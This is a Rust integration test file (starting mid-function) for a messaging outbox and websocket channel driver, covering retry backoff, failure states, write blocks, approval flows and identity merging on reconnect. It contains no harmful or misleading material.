    let row1 = tk_ch::outbound(store)
        .unwrap()
        .into_iter()
        .find(|r| r.id == m1)
        .unwrap();
    assert_eq!(
        row1.status, "pending",
        "pre-dispatch Degraded must stay pending, never unknown"
    );
    let ss1 = store
        .read(|r| steve_channels::send_state::get(r, &m1))
        .unwrap()
        .unwrap();
    assert_eq!(
        ss1.first_at, None,
        "pre-dispatch Degraded must not set first_at"
    );
    assert_eq!(ss1.attempts, 0);
    assert!(fake.sent_messages().is_empty());

    let next1 = due.next_due().await.unwrap().expect("deferred next_due #1");
    assert_eq!(next1, t_send_at + 2_000);

    let t_half = h.env.clock.advance(1_500);
    due.run_due(t_half).await.unwrap();
    assert_eq!(due.next_due().await.unwrap(), Some(next1));

    let t2 = h.env.clock.advance(500);
    due.run_due(t2).await.unwrap();
    let next2 = due.next_due().await.unwrap().expect("deferred next_due #2");
    assert!(
        next2 >= t2 + 4_000,
        "exponential backoff #2 must be >=4s, got {}",
        next2 - t2
    );

    // 2s later tick is skipped cleanly without retrying!
    let t_skip = h.env.clock.advance(2_000);
    due.run_due(t_skip).await.unwrap();
    assert_eq!(due.next_due().await.unwrap(), Some(next2));

    let t3 = h.env.clock.advance(2_000);
    due.run_due(t3).await.unwrap();
    let next3 = due.next_due().await.unwrap().expect("deferred next_due #3");
    assert!(
        next3 >= t3 + 8_000,
        "exponential backoff #3 must be >=8s, got {}",
        next3 - t3
    );

    // Reaching LATE_MS (1h) transitions pending -> failed with FAIL_OPTIONS (not UNKNOWN_OPTIONS).
    let target_late = t_send_at + LATE_MS + 1;
    let t_late = h.env.clock.advance(target_late - t3);
    due.run_due(t_late).await.unwrap();
    let failed1 = tk_ch::outbound(store)
        .unwrap()
        .into_iter()
        .find(|r| r.id == m1)
        .unwrap();
    assert_eq!(failed1.status, "failed");
    let dec1 = failed1.decision.expect("late defer fail decision card");
    assert_eq!(
        dec1.options.iter().map(String::as_str).collect::<Vec<_>>(),
        FAIL_OPTIONS
    );
    assert!(
        !dec1.question.contains("可能已经发出"),
        "must not claim possibly sent: {}",
        dec1.question
    );
    assert!(
        store
            .read(|r| steve_channels::write_blocks::active(r, &conn, &sibling_space_id, t_late))
            .unwrap()
            .is_none()
    );

    // 2. Degraded -> recovers to Ready while ParticipationMode::Off: fails immediately (NOT unknown).
    fake.set_auth_and_write_policy(AuthState::Ready, WritePolicy::Allowed, None);
    eventually("driver ready for m2 setup", || async {
        h.channels
            .drivers()
            .get(&conn)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Ready)
    })
    .await;
    let m2 = approve_and_make_due("k_deg_rec_local", "msg recovers into space_off").await;
    fake.set_auth_and_write_policy(
        AuthState::Degraded,
        WritePolicy::Allowed,
        Some("reconnecting".into()),
    );
    eventually("driver Degraded for m2", || async {
        h.channels
            .drivers()
            .get(&conn)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Degraded)
    })
    .await;
    let t_m2 = h.env.clock.advance(11_000);
    due.run_due(t_m2).await.unwrap();
    assert_eq!(
        tk_ch::outbound(store)
            .unwrap()
            .into_iter()
            .find(|r| r.id == m2)
            .unwrap()
            .status,
        "pending"
    );

    store
        .write(|w| {
            space_prefs::set_participation_mode(
                w,
                &group_space_id,
                steve_types::ParticipationMode::Off,
                true,
                3,
                t_m2 + 1,
            )
        })
        .unwrap();
    fake.set_auth_and_write_policy(AuthState::Ready, WritePolicy::Allowed, None);
    eventually("driver Ready for m2", || async {
        h.channels
            .drivers()
            .get(&conn)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Ready)
    })
    .await;
    due.run_due(h.channels.now()).await.unwrap();
    let res2 = tk_ch::outbound(store)
        .unwrap()
        .into_iter()
        .find(|r| r.id == m2)
        .unwrap();
    assert_eq!(
        res2.status, "failed",
        "recovered local refusal must become failed, not unknown"
    );
    assert!(
        res2.decision
            .as_ref()
            .is_some_and(|d| d.question.contains("[hub_write_gate space_off]")),
        "expected space_off card: {:?}",
        res2.decision
    );
    assert!(
        store
            .read(|r| steve_channels::write_blocks::active(
                r,
                &conn,
                &sibling_space_id,
                h.channels.now()
            ))
            .unwrap()
            .is_none()
    );

    // 3. Degraded -> recovers to Ready -> upstream -32006 WriteForbidden:
    //    becomes failed AND records 24h connection write block (NOT swallowed into unknown).
    store
        .write(|w| {
            space_prefs::set_participation_mode(
                w,
                &group_space_id,
                steve_types::ParticipationMode::Active,
                true,
                4,
                h.channels.now() + 1,
            )
        })
        .unwrap();
    let m3 = approve_and_make_due("k_deg_rec_ext32006", "msg recovers into -32006").await;
    fake.set_auth_and_write_policy(
        AuthState::Degraded,
        WritePolicy::Allowed,
        Some("reconnecting".into()),
    );
    eventually("driver Degraded for m3", || async {
        h.channels
            .drivers()
            .get(&conn)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Degraded)
    })
    .await;
    let t_m3 = h.env.clock.advance(11_000);
    due.run_due(t_m3).await.unwrap();
    assert_eq!(
        tk_ch::outbound(store)
            .unwrap()
            .into_iter()
            .find(|r| r.id == m3)
            .unwrap()
            .status,
        "pending"
    );

    fake.fail_next_send_with(ChannelError::write_forbidden());
    fake.set_auth_and_write_policy(AuthState::Ready, WritePolicy::Allowed, None);
    eventually("driver Ready for m3", || async {
        h.channels
            .drivers()
            .get(&conn)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Ready)
    })
    .await;
    due.run_due(h.channels.now()).await.unwrap();
    let res3 = tk_ch::outbound(store)
        .unwrap()
        .into_iter()
        .find(|r| r.id == m3)
        .unwrap();
    assert_eq!(
        res3.status, "failed",
        "recovered -32006 must fail cleanly, not loop as unknown"
    );
    let q3 = res3.decision.expect("-32006 decision card").question;
    assert!(
        q3.contains("[ext_ws write_forbidden (-32006)]"),
        "expected -32006 card: {q3}"
    );
    let block = store
        .read(|r| {
            steve_channels::write_blocks::active(r, &conn, &sibling_space_id, h.channels.now())
        })
        .unwrap();
    assert!(
        block
            .as_deref()
            .is_some_and(|s| s.contains("write_forbidden (-32006)")),
        "recovered -32006 must record connection write_blocks: {block:?}"
    );
    let _ = BlockScope::Connection;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ext_ws_e2e_settle_unknown_applies_backoff_during_dedup_window() {
    use steve_channels::outbound::QueueDue;
    use steve_runtime::due::DueSource;
    use steve_store::testkit::channels as tk_ch;

    let h = OutboxTestEnv::with_stub(None);
    let fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    let server = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, fake.clone())
        .await
        .expect("start ws server");
    let mut fields = BTreeMap::new();
    fields.insert(ext_ws::URL.to_string(), Zeroizing::new(server.ws_url()));
    fields.insert(
        ext_ws::TOKEN.to_string(),
        Zeroizing::new(DEFAULT_TEST_WS_TOKEN.to_string()),
    );
    let conn = h
        .conns
        .create(&caller(WS, ME), ext_ws::ADAPTER, &fields, json!({}))
        .await
        .expect("create ws connection")
        .id;
    h.flush_events().await;
    eventually("driver ready for unknown backoff test", || async {
        h.channels.drivers().get(&conn).is_some() && fake.subscriber_count() > 0
    })
    .await;

    h.env
        .gateway
        .script(CHECK_HEAD, r#"{"verdict":"pass","spans":[]}"#);
    let peer_loc = fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("ping"),
        None,
        None,
    );
    let peer_ext = peer_loc.platform_id.as_ref().unwrap().as_str().to_owned();
    let peer_slot = Arc::new(Mutex::new(None::<String>));
    eventually("peer msg stored", || {
        let store = h.env.store();
        let peer_ext = peer_ext.clone();
        let conn_id = conn.clone();
        let slot = peer_slot.clone();
        async move {
            let pm = store
                .read(|r| -> steve_channels::ChannelResult<_> {
                    let Some(g) = spaces::find_as(r, WS, &conn_id, DEFAULT_GROUP_SPACE, None)?
                    else {
                        return Ok(None);
                    };
                    Ok(steve_store::channel_message_repo::ingress::by_external(
                        r, &g.id, &peer_ext,
                    )?)
                })
                .ok()
                .flatten();
            if let Some(id) = pm {
                *slot.lock().unwrap() = Some(id);
                true
            } else {
                false
            }
        }
    })
    .await;
    let peer_msg_id = peer_slot.lock().unwrap().clone().unwrap();
    let store = h.env.store();
    let who = caller(WS, ME);

    let d = h
        .outbox
        .submit(
            &h.channels,
            &who,
            DeliveryIntent {
                key: "k_unk_backoff".into(),
                identity: PipelineIdentity::AsYou,
                content: PipelineContent {
                    markdown: "hello post-dispatch timeout".into(),
                    ..Default::default()
                },
                source_message_id: Some(peer_msg_id),
                space_id: None,
                party_id: None,
                reason: "reply".into(),
                urgency: "normal".into(),
            },
        )
        .await
        .expect("submit outbox");
    eventually("draft check settles", || async {
        let pending = tk_ch::inspect::messages::message_count_by_draft(store).unwrap()[0]
            .as_i64()
            .unwrap();
        if pending == 0 {
            return true;
        }
        h.outbox.send_due(&h.channels).await;
        false
    })
    .await;
    steve_modules::decisions::dispatch(
        &h.env.modules,
        &who,
        d.decision_id.as_deref().unwrap(),
        "yes",
        "",
    )
    .expect("approve draft")
    .expect("decision");
    let now_unk = h.env.clock.advance(11_000);
    fake.fail_next_send_with(ChannelError::simple(
        ChannelErrorCode::NetworkTimeout,
        RetryDirective::Backoff,
        ErrorScope::Operation,
    ));
    let due = QueueDue {
        channels: h.channels.downgrade(),
        outbox: h.outbox.clone(),
    };
    due.run_due(now_unk)
        .await
        .expect("run_due triggers timeout");
    let ss0 = store
        .read(|r| steve_channels::send_state::get(r, &d.message_id))
        .unwrap()
        .unwrap();
    assert_eq!(ss0.attempts, 1);
    assert!(ss0.first_at.is_some());

    // Start background maintenance queue: must NOT retry every 2s inside the unknown backoff window.
    let q = h.outbox.clone().spawn_queue(&h.channels);
    tokio::time::sleep(Duration::from_millis(40)).await;
    assert_eq!(
        store
            .read(|r| steve_channels::send_state::get(r, &d.message_id))
            .unwrap()
            .unwrap()
            .attempts,
        1
    );

    // At +2s and +4s, attempts must still be 1 (initial unknown backoff >= 5s).
    h.env.clock.advance(2_000);
    tokio::time::sleep(Duration::from_millis(40)).await;
    assert_eq!(
        store
            .read(|r| steve_channels::send_state::get(r, &d.message_id))
            .unwrap()
            .unwrap()
            .attempts,
        1,
        "settle_unknown must back off past 2s tick"
    );

    h.env.clock.advance(2_000);
    tokio::time::sleep(Duration::from_millis(40)).await;
    assert_eq!(
        store
            .read(|r| steve_channels::send_state::get(r, &d.message_id))
            .unwrap()
            .unwrap()
            .attempts,
        1,
        "settle_unknown must back off past 4s tick"
    );

    // Advance past 5s backoff -> retry succeeds cleanly!
    h.env.clock.advance(2_000);
    eventually("unknown message recovers after backoff", || async {
        tk_ch::outbound(store)
            .unwrap()
            .into_iter()
            .find(|r| r.id == d.message_id)
            .is_some_and(|r| r.status == "sent")
    })
    .await;
    q.stop();
    q.await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ext_ws_e2e_reply_style_message_retry_approve_and_fail_closed_mixed_sources() {
    use steve_store::channel_spaces::preferences as space_prefs;
    use steve_store::testkit::channels as tk_ch;

    let h = OutboxTestEnv::with_stub(None);
    let fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    let server = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, fake.clone())
        .await
        .expect("start ws server");
    let mut fields = BTreeMap::new();
    fields.insert(ext_ws::URL.to_string(), Zeroizing::new(server.ws_url()));
    fields.insert(
        ext_ws::TOKEN.to_string(),
        Zeroizing::new(DEFAULT_TEST_WS_TOKEN.to_string()),
    );
    let conn = h
        .conns
        .create(&caller(WS, ME), ext_ws::ADAPTER, &fields, json!({}))
        .await
        .expect("create ws connection")
        .id;
    h.flush_events().await;
    eventually("driver ready for reply=message test", || async {
        h.channels.drivers().get(&conn).is_some() && fake.subscriber_count() > 0
    })
    .await;

    h.env
        .gateway
        .script(CHECK_HEAD, r#"{"verdict":"pass","spans":[]}"#);
    h.env
        .gateway
        .script("你是一道隐私关卡", r#"{"verdict":"safe","why":"公开询问"}"#);
    h.env.gateway.script(
        H_SAFETY,
        r#"{"text":"已完成查询。","needs_approval":false,"why":"按指令"}"#,
    );
    seed::connections::set_channel_trigger(
        h.env.store(),
        &json!({"on":true,"words":["/a"],"where":["*"],"who":["*"],"reply":"message","mark":true})
            .to_string(),
        &conn,
    )
    .expect("set reply=message /a trigger");

    let peer_loc = fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("peer msg"),
        None,
        None,
    );
    let peer_ext = peer_loc.platform_id.as_ref().unwrap().as_str().to_owned();
    let slot = Arc::new(Mutex::new(None::<(String, String)>));
    eventually("group and peer msg stored", || {
        let store = h.env.store();
        let peer_ext = peer_ext.clone();
        let conn_id = conn.clone();
        let slot = slot.clone();
        async move {
            let out = store.read(|r| -> steve_channels::ChannelResult<_> {
                let g = spaces::find_as(r, WS, &conn_id, DEFAULT_GROUP_SPACE, None)?;
                let pm = match g.as_ref() {
                    Some(s) => steve_store::channel_message_repo::ingress::by_external(
                        r, &s.id, &peer_ext,
                    )?,
                    None => None,
                };
                Ok((g.map(|s| s.id), pm))
            });
            if let Ok((Some(g), Some(pm))) = out {
                *slot.lock().unwrap() = Some((g, pm));
                true
            } else {
                false
            }
        }
    })
    .await;
    let (group_space_id, peer_msg_id) = slot.lock().unwrap().clone().unwrap();
    let store = h.env.store();
    let who = caller(WS, ME);
    let now = h.channels.now();

    store
        .write(|w| {
            space_prefs::set_participation_mode(
                w,
                &group_space_id,
                steve_types::ParticipationMode::Off,
                true,
                1,
                now + 1,
            )
        })
        .unwrap();

    // 1. `reply = "message"` clears `row.reply_to`: retry (`fail/retry`) of failed owner `/a` MUST pass!
    fake.fail_next_send_with(ChannelError::simple(
        ChannelErrorCode::UnsupportedContent,
        RetryDirective::Never,
        ErrorScope::Operation,
    ));
    fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner"),
        ActorOrigin::SelfManual,
        MessageContent::plain("/a 重试发送"),
        None,
        None,
    );
    let failed_slot = Arc::new(Mutex::new(None::<(String, String)>));
    eventually("failed owner /a with reply=message enters failed", || {
        let slot = failed_slot.clone();
        async move {
            let found = tk_ch::outbound(store)
                .unwrap()
                .into_iter()
                .find(|r| r.status == "failed" && r.decision.is_some());
            if let Some(r) = found {
                *slot.lock().unwrap() = Some((r.id, r.decision.unwrap().id));
                true
            } else {
                false
            }
        }
    })
    .await;
    let (m_retry, d_retry) = failed_slot.lock().unwrap().clone().unwrap();
    let row_retry = store
        .read(|r| steve_store::channel_message_repo::outbound::send_row(r, &m_retry))
        .unwrap()
        .unwrap();
    assert_eq!(row_retry.reply_to, None, "reply=message clears reply_to");
    assert_eq!(row_retry.on_behalf, "proxy");

    steve_modules::decisions::dispatch(&h.env.modules, &who, &d_retry, "retry", "")
        .expect("retry dispatch")
        .expect("decision");
    h.env.clock.advance(11_000);
    assert_eq!(h.outbox.send_due(&h.channels).await, 1);
    assert_eq!(fake.sent_messages().len(), 1);

    // 2. `approve/yes` on owner `/a` draft (`needs_approval = true`) under `reply = "message"` MUST pass!
    h.env.gateway.unscript(H_SAFETY);
    h.env.gateway.script(
        H_SAFETY,
        r#"{"text":"草稿待审批。","needs_approval":true,"why":"需要确认"}"#,
    );
    fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner"),
        ActorOrigin::SelfManual,
        MessageContent::plain("/a 写个草稿"),
        None,
        None,
    );
    let draft_slot = Arc::new(Mutex::new(None::<(String, String)>));
    eventually("draft owner /a under reply=message created", || {
        let slot = draft_slot.clone();
        let outbox = h.outbox.clone();
        let channels = h.channels.clone();
        async move {
            let found = tk_ch::outbound(store)
                .unwrap()
                .into_iter()
                .find(|r| r.status == "draft" && r.decision.is_some());
            if let Some(r) = found {
                *slot.lock().unwrap() = Some((r.id, r.decision.unwrap().id));
                true
            } else {
                outbox.send_due(&channels).await;
                false
            }
        }
    })
    .await;
    let (m_approve, d_approve) = draft_slot.lock().unwrap().clone().unwrap();
    steve_modules::decisions::dispatch(&h.env.modules, &who, &d_approve, "yes", "")
        .expect("approve draft")
        .expect("decision");
    h.env.clock.advance(11_000);
    assert_eq!(h.outbox.send_due(&h.channels).await, 1);
    assert_eq!(fake.sent_messages().len(), 2);
    assert_eq!(
        tk_ch::outbound(store)
            .unwrap()
            .into_iter()
            .find(|r| r.id == m_approve)
            .unwrap()
            .status,
        "sent"
    );

    // 3. Multi-source bound row containing ANY non-owner source MUST fail closed as `space_off`.
    fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner"),
        ActorOrigin::SelfManual,
        MessageContent::plain("/a 混入他人源"),
        None,
        None,
    );
    let mixed_slot = Arc::new(Mutex::new(None::<(String, String)>));
    eventually("mixed-source owner /a draft created", || {
        let slot = mixed_slot.clone();
        let outbox = h.outbox.clone();
        let channels = h.channels.clone();
        async move {
            let found = tk_ch::outbound(store)
                .unwrap()
                .into_iter()
                .find(|r| r.status == "draft" && r.decision.is_some());
            if let Some(r) = found {
                *slot.lock().unwrap() = Some((r.id, r.decision.unwrap().id));
                true
            } else {
                outbox.send_due(&channels).await;
                false
            }
        }
    })
    .await;
    let (m_mixed, d_mixed) = mixed_slot.lock().unwrap().clone().unwrap();
    store
        .write(|w| {
            steve_store::channel_message_repo::incoming_reactions::record_reply_source(
                w,
                &m_mixed,
                &peer_msg_id,
            )
        })
        .unwrap();
    steve_modules::decisions::dispatch(&h.env.modules, &who, &d_mixed, "yes", "")
        .expect("approve mixed draft")
        .expect("decision");
    h.env.clock.advance(11_000);
    assert_eq!(h.outbox.send_due(&h.channels).await, 0);
    let mixed_err = tk_ch::outbound(store)
        .unwrap()
        .into_iter()
        .find(|r| r.id == m_mixed)
        .and_then(|r| r.decision)
        .expect("fail card for mixed sources")
        .question;
    assert!(
        mixed_err.contains("[hub_write_gate space_off]"),
        "mixed source must fail closed as space_off, got: {mixed_err}"
    );
    assert_eq!(fake.sent_messages().len(), 2);
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ext_ws_reconnect_reclaims_post_connect_contact_and_attaches_unclaimed_keys() {
    use steve_channel_api::{IdentityKey, IdentityKeyKind};
    use steve_modules::accounts::{Hints, identify};
    use steve_store::testkit::modules::connections_pairing as acc_fixture;

    let h = Harness::new();
    let tmp = tempfile::tempdir().unwrap();
    let sock_self = tmp.path().join("reclaim-self.sock");
    let sock_bot = tmp.path().join("reclaim-bot.sock");

    // 1. Initial DelegatedUser connect WITHOUT cross_app_keys: only `fake-realm-1:id:ou_owner_1`
    //    is bound to 我.
    let fake1 = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake1.set_self_principal(PrincipalRef::human(DEFAULT_OWNER_ID, "Owner"));
    let srv1 = UnixChannelServer::bind(&sock_self, fake1.clone()).expect("bind srv1");
    let conn = h.connect_unix(ext_ws::ADAPTER, &sock_self, json!({})).await;
    eventually("srv1 connected", || async {
        h.channels.drivers().get(&conn).is_some() && fake1.subscriber_count() > 0
    })
    .await;

    // 2. Also connect a bot (`ext_ws.bot`) initially without cross_app_keys.
    let fake_bot1 = Arc::new(FakeChannelDriver::new(CapabilityProfile::FullBot));
    fake_bot1.set_self_principal(PrincipalRef::bot(DEFAULT_BOT_ID, "Steve Bot"));
    let srv_bot1 = UnixChannelServer::bind(&sock_bot, fake_bot1.clone()).expect("bind srv_bot1");
    let bot_conn = h
        .connect_unix(ext_ws::BOT_ADAPTER, &sock_bot, json!({}))
        .await;
    eventually("bot srv1 connected", || async {
        h.channels.drivers().get(&bot_conn).is_some() && fake_bot1.subscriber_count() > 0
    })
    .await;

    // 3. Pause both cleanly so servers swap cleanly while offline.
    let who = caller(WS, ME);
    h.conns.patch(&who, &conn, Some(true), None).unwrap();
    h.conns.patch(&who, &bot_conn, Some(true), None).unwrap();
    h.flush_events().await;
    eventually("both feeds paused", || async {
        h.channels.drivers().get(&conn).is_none() && h.channels.drivers().get(&bot_conn).is_none()
    })
    .await;
    drop(srv1);
    drop(srv_bot1);

    // 4. After initial connect, contacts holding `{realm}:stable:{union}` are seen (e.g. via
    //    inbound messages or peer sync); `mail` key `owner_reclaim@example.com` stays unclaimed.
    let (seen_union, seen_bot_union) = h
        .env
        .store()
        .write(|tx| {
            let u = identify(
                tx,
                WS,
                ME,
                ext_ws::SYSTEM,
                "fake-realm-1:stable:on_owner_reclaim",
                &Hints::default(),
            )?
            .party_id;
            let b = identify(
                tx,
                WS,
                ME,
                ext_ws::SYSTEM,
                "fake-realm-1:stable:on_bot_reclaim",
                &Hints::default(),
            )?
            .party_id;
            Ok::<_, steve_modules::ApiError>((u, b))
        })
        .unwrap();

    // 5. Reconnect with Ready hello now carrying `UnionId` + `Email` on `self_principal`.
    let fake2 = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake2.set_self_principal(
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner")
            .with_cross_app_key(IdentityKey::new(
                IdentityKeyKind::UnionId,
                "on_owner_reclaim",
            ))
            .with_cross_app_key(IdentityKey::new(
                IdentityKeyKind::Email,
                "Owner_Reclaim@example.com",
            )),
    );
    let _srv2 = UnixChannelServer::bind(&sock_self, fake2.clone()).expect("bind srv2");

    let fake_bot2 = Arc::new(FakeChannelDriver::new(CapabilityProfile::FullBot));
    fake_bot2.set_self_principal(
        PrincipalRef::bot(DEFAULT_BOT_ID, "Steve Bot")
            .with_cross_app_key(IdentityKey::new(IdentityKeyKind::UnionId, "on_bot_reclaim")),
    );
    let _srv_bot2 = UnixChannelServer::bind(&sock_bot, fake_bot2.clone()).expect("bind srv_bot2");

    h.conns.patch(&who, &conn, Some(false), None).unwrap();
    h.conns.patch(&who, &bot_conn, Some(false), None).unwrap();
    h.flush_events().await;
    eventually("reconnected drivers ready", || async {
        h.channels
            .drivers()
            .get(&conn)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Ready)
            && fake2.subscriber_count() > 0
            && h.channels
                .drivers()
                .get(&bot_conn)
                .is_some_and(|b| b.effective_hello().auth_state == AuthState::Ready)
            && fake_bot2.subscriber_count() > 0
    })
    .await;

    let me_id = acc_fixture::owner_contact(h.env.store(), ME)
        .unwrap()
        .as_str()
        .expect("me")
        .to_string();

    // Wait briefly / verify reclaim happened during ExtWsHook::once().
    eventually("self union contact merged into 我", || async {
        acc_fixture::party_status(h.env.store(), &seen_union).ok() == Some(json!("merged"))
    })
    .await;
    assert_eq!(
        acc_fixture::merged_into(h.env.store(), &seen_union).unwrap(),
        json!(me_id)
    );

    let mail_party = h
        .env
        .store()
        .read(|r| {
            let acc = steve_store::Accounts(r)
                .by_handle(WS, "email", "owner_reclaim@example.com")?
                .expect("mail handle attached to 我");
            let row = steve_store::Accounts(r)
                .get(&acc)?
                .expect("mail account row");
            Ok::<_, steve_store::StoreError>(row.party_id)
        })
        .unwrap();
    assert_eq!(mail_party, me_id);

    // Bot reconnect must NEVER claim or merge into 我.
    assert_eq!(
        acc_fixture::party_status(h.env.store(), &seen_bot_union).unwrap(),
        json!("active")
    );
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ext_ws_reconnect_degraded_skips_reclaim_confirmed_proposes_once_and_unproven_me_refuses() {
    use steve_channel_api::{IdentityKey, IdentityKeyKind};
    use steve_modules::accounts::{Hints, identify};
    use steve_store::testkit::modules::connections_pairing as acc_fixture;

    let h = Harness::new();
    let tmp = tempfile::tempdir().unwrap();
    let sock = tmp.path().join("reclaim-edge.sock");
    let who = caller(WS, ME);

    // 1. Initial DelegatedUser connect without cross_app_keys.
    let fake1 = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake1.set_self_principal(PrincipalRef::human(DEFAULT_OWNER_ID, "Owner"));
    let srv1 = UnixChannelServer::bind(&sock, fake1.clone()).expect("bind srv1");
    let conn = h.connect_unix(ext_ws::ADAPTER, &sock, json!({})).await;
    eventually("srv1 connected", || async {
        h.channels.drivers().get(&conn).is_some() && fake1.subscriber_count() > 0
    })
    .await;

    h.conns.patch(&who, &conn, Some(true), None).unwrap();
    h.flush_events().await;
    eventually("paused", || async {
        h.channels.drivers().get(&conn).is_none()
    })
    .await;
    drop(srv1);

    let me_id = acc_fixture::owner_contact(h.env.store(), ME)
        .unwrap()
        .as_str()
        .expect("me")
        .to_string();

    // Seed an unconfirmed contact (`on_degraded`) AND a manually confirmed contact (`on_manual`).
    let (seen_unconf, seen_manual) = h
        .env
        .store()
        .write(|tx| {
            let u = identify(
                tx,
                WS,
                ME,
                ext_ws::SYSTEM,
                "fake-realm-1:stable:on_degraded",
                &Hints::default(),
            )?
            .party_id;
            let m = identify(
                tx,
                WS,
                ME,
                ext_ws::SYSTEM,
                "fake-realm-1:stable:on_manual",
                &Hints::default(),
            )?
            .party_id;
            Ok::<_, steve_modules::ApiError>((u, m))
        })
        .unwrap();
    acc_fixture::confirm_contact(h.env.store(), &seen_manual).expect("confirm manual");

    // 2. Reconnect with `AuthState::Degraded`: must NOT reclaim or propose yet.
    let fake2 = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake2.set_self_principal(
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner")
            .with_cross_app_key(IdentityKey::new(IdentityKeyKind::UnionId, "on_degraded"))
            .with_cross_app_key(IdentityKey::new(IdentityKeyKind::UnionId, "on_manual")),
    );
    fake2.set_auth_and_write_policy(
        AuthState::Degraded,
        WritePolicy::Restricted,
        Some("gateway_disconnected".into()),
    );
    let srv2 = UnixChannelServer::bind(&sock, fake2.clone()).expect("bind srv2");
    h.conns.patch(&who, &conn, Some(false), None).unwrap();
    h.flush_events().await;
    eventually("degraded srv2 connected", || async {
        h.channels
            .drivers()
            .get(&conn)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Degraded)
            && fake2.subscriber_count() > 0
    })
    .await;
    assert_eq!(
        acc_fixture::party_status(h.env.store(), &seen_unconf).unwrap(),
        json!("active"),
        "Degraded handshake must not auto-merge into 我"
    );
    assert!(
        acc_fixture::open_merge_proposals(h.env.store(), &seen_manual, &me_id)
            .unwrap()
            .is_empty(),
        "Degraded handshake must not open merge proposal"
    );

    // 3. Reconnect with `AuthState::Ready`: `seen_unconf` merges, `seen_manual` opens one proposal.
    h.conns.patch(&who, &conn, Some(true), None).unwrap();
    h.flush_events().await;
    eventually("paused before ready", || async {
        h.channels.drivers().get(&conn).is_none()
    })
    .await;
    drop(srv2);

    let fake3 = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake3.set_self_principal(
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner")
            .with_cross_app_key(IdentityKey::new(IdentityKeyKind::UnionId, "on_degraded"))
            .with_cross_app_key(IdentityKey::new(IdentityKeyKind::UnionId, "on_manual")),
    );
    let srv3 = UnixChannelServer::bind(&sock, fake3.clone()).expect("bind srv3");
    h.conns.patch(&who, &conn, Some(false), None).unwrap();
    h.flush_events().await;
    eventually("ready srv3 reclaimed unconfirmed", || async {
        acc_fixture::party_status(h.env.store(), &seen_unconf).ok() == Some(json!("merged"))
            && acc_fixture::open_merge_proposals(h.env.store(), &seen_manual, &me_id)
                .ok()
                .is_some_and(|v| v.len() == 1)
    })
    .await;
    assert_eq!(
        acc_fixture::party_status(h.env.store(), &seen_manual).unwrap(),
        json!("active")
    );

    // 4. Reconnect again: no duplicate open proposal; and if me loses `"me"` rel (`129.sql` shape),
    //    newly discovered contacts & email aliases are NOT reclaimed or attached.
    h.conns.patch(&who, &conn, Some(true), None).unwrap();
    h.flush_events().await;
    eventually("paused before unproven check", || async {
        h.channels.drivers().get(&conn).is_none()
    })
    .await;
    drop(srv3);

    acc_fixture::strip_me_proof(h.env.store(), &me_id).expect("strip me proof");
    let seen_unproven = h
        .env
        .store()
        .write(|tx| {
            identify(
                tx,
                WS,
                ME,
                ext_ws::SYSTEM,
                "fake-realm-1:stable:on_unproven",
                &Hints::default(),
            )
            .map(|x| x.party_id)
        })
        .unwrap();

    let fake4 = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake4.set_self_principal(
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner")
            .with_cross_app_key(IdentityKey::new(IdentityKeyKind::UnionId, "on_manual"))
            .with_cross_app_key(IdentityKey::new(IdentityKeyKind::UnionId, "on_unproven"))
            .with_cross_app_key(IdentityKey::new(
                IdentityKeyKind::Email,
                "unproven_ws@example.com",
            )),
    );
    let _srv4 = UnixChannelServer::bind(&sock, fake4.clone()).expect("bind srv4");
    h.conns.patch(&who, &conn, Some(false), None).unwrap();
    h.flush_events().await;
    eventually("srv4 ready", || async {
        h.channels
            .drivers()
            .get(&conn)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Ready)
            && fake4.subscriber_count() > 0
    })
    .await;

    assert_eq!(
        acc_fixture::open_merge_proposals(h.env.store(), &seen_manual, &me_id)
            .unwrap()
            .len(),
        1,
        "confirmed proposal count must remain 1"
    );
    assert_eq!(
        acc_fixture::party_status(h.env.store(), &seen_unproven).unwrap(),
        json!("active"),
        "unproven me party must not reclaim contacts"
    );
    let email_acc = h
        .env
        .store()
        .read(|r| steve_store::Accounts(r).by_handle(WS, "email", "unproven_ws@example.com"))
        .unwrap();
    assert_eq!(
        email_acc, None,
        "unproven me party must not attach unclaimed mail alias"
    );
}

